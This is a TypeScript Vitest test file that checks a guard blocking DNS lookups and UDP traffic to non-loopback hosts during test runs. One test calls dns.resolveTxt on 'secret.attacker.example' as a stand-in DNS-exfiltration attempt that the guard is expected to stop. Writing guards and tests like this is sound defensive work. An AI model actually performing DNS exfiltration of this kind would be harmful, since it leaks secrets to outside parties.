import dgram from "node:dgram";
import dns from "node:dns";
import { afterEach, describe, expect, it } from "vitest";

import { isLoopbackHost, isNetworkGuardEnabled, NetworkBlockedError } from "./no-network";

/** The per-worker violation list the guard's `afterEach` reads (see `no-network.ts`). */
type GuardState = { violations: string[]; first?: Error };
const GUARD = Symbol.for("munib-tracker.no-network");

function guardState(): GuardState {
  const state = (process as unknown as { [GUARD]?: GuardState })[GUARD];
  if (!state) throw new Error("no-network guard is not installed in this worker");
  return state;
}

/**
 * These tests trigger the guard on purpose; clear what it recorded so the
 * guard's own `afterEach` does not fail them. Registered here, so it runs
 * before the setup file's hook (Vitest runs `afterEach` hooks in reverse).
 */
afterEach(() => {
  const state = guardState();
  state.violations.length = 0;
  state.first = undefined;
});

/** Recorded violations, read before the cleanup hook. */
const recorded = () => [...guardState().violations];

describe("isLoopbackHost", () => {
  it.each([
    ["localhost", true],
    ["api.localhost", true],
    ["127.0.0.1", true],
    ["127.10.20.30", true],
    ["::1", true],
    ["[::1]", true],
    ["0.0.0.0", true],
    ["::ffff:127.0.0.1", true],
    [undefined, true],
    ["example.com", false],
    ["169.254.169.254", false],
    ["10.0.0.1", false],
    ["localhost.evil.example", false],
  ])("%j -> %j", (host, expected) => {
    expect(isLoopbackHost(host)).toBe(expected);
  });
});

describe("dns guard", () => {
  it("blocks a callback lookup of a public name", () => {
    expect(() => dns.lookup("example.com", () => {})).toThrow(NetworkBlockedError);
    expect(recorded()).toEqual(["dns.lookup example.com"]);
  });

  it("blocks resolve* and reverse (DNS exfiltration without any socket)", () => {
    expect(() => dns.resolveTxt("secret.attacker.example", () => {})).toThrow(NetworkBlockedError);
    expect(() => dns.resolve4("example.com", () => {})).toThrow(NetworkBlockedError);
    expect(() => dns.reverse("8.8.8.8", () => {})).toThrow(NetworkBlockedError);
    expect(recorded()).toHaveLength(3);
  });

  it("rejects the promise API and Resolver instances", async () => {
    await expect(dns.promises.lookup("example.com")).rejects.toBeInstanceOf(NetworkBlockedError);
    await expect(new dns.promises.Resolver().resolveMx("example.com")).rejects.toBeInstanceOf(
      NetworkBlockedError,
    );
    expect(() => new dns.Resolver().resolve6("example.com", () => {})).toThrow(NetworkBlockedError);
    expect(recorded()).toHaveLength(3);
  });

  it("still resolves loopback names", async () => {
    const { address } = await dns.promises.lookup("localhost");
    expect(isLoopbackHost(address)).toBe(true);
    expect(recorded()).toEqual([]);
  });
});

describe("dgram guard", () => {
  it("blocks UDP sends and connects to a public address", () => {
    const socket = dgram.createSocket("udp4");
    try {
      expect(() => socket.send("x", 53, "203.0.113.7")).toThrow(NetworkBlockedError);
      expect(() => socket.send(Buffer.from("x"), 0, 1, 53, "203.0.113.7")).toThrow(
        NetworkBlockedError,
      );
      expect(() => socket.connect(53, "203.0.113.7")).toThrow(NetworkBlockedError);
      expect(recorded()).toEqual([
        "dgram.send 203.0.113.7",
        "dgram.send 203.0.113.7",
        "dgram.connect 203.0.113.7",
      ]);
    } finally {
      socket.close();
    }
  });

  it("allows a loopback UDP send", async () => {
    const socket = dgram.createSocket("udp4");
    try {
      await new Promise<void>((resolve, reject) => {
        socket.send("x", 9, "127.0.0.1", (error) => (error ? reject(error) : resolve()));
      });
      expect(recorded()).toEqual([]);
    } finally {
      socket.close();
    }
  });
});

describe("isNetworkGuardEnabled", () => {
  it("is on by default", () => {
    expect(isNetworkGuardEnabled({})).toBe(true);
    expect(isNetworkGuardEnabled({ CI: "true" })).toBe(true);
  });

  it("honours TEST_ALLOW_NETWORK=1 locally", () => {
    expect(isNetworkGuardEnabled({ TEST_ALLOW_NETWORK: "1" })).toBe(false);
    expect(isNetworkGuardEnabled({ TEST_ALLOW_NETWORK: "1", CI: "false" })).toBe(false);
    expect(isNetworkGuardEnabled({ TEST_ALLOW_NETWORK: "1", CI: "0" })).toBe(false);
  });

  it.each(["true", "1", "yes"])("refuses TEST_ALLOW_NETWORK=1 when CI=%j", (ci) => {
    expect(() => isNetworkGuardEnabled({ TEST_ALLOW_NETWORK: "1", CI: ci })).toThrow(
      /not allowed when CI is set/,
    );
  });
});
